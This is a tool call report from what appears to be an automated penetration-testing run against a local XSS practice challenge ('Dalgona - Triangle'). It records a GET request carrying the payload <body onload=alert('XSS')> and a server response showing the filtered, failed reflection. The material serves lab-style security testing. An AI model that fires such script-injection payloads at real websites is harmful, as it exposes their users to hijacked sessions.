# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: probe_body_onload_filter
- **Call ID**: 3KlZmsC64ncwx54aYBjELxpbnBQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<body onload=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (220 bytes):
GET /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 188ns, connect: 745.757µs, server: 181.376317ms, total: 183.726801ms
[info] response: HTTP/1.0 200 OK (body size: 921)
[info] response packet [size:1076] saved to /home/djx/yakit-projects/temp/http-response-3874499041.txt
[info] response packet (1076 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:04:37 GMT
Content-Length: 921


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<body onload=alert()>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
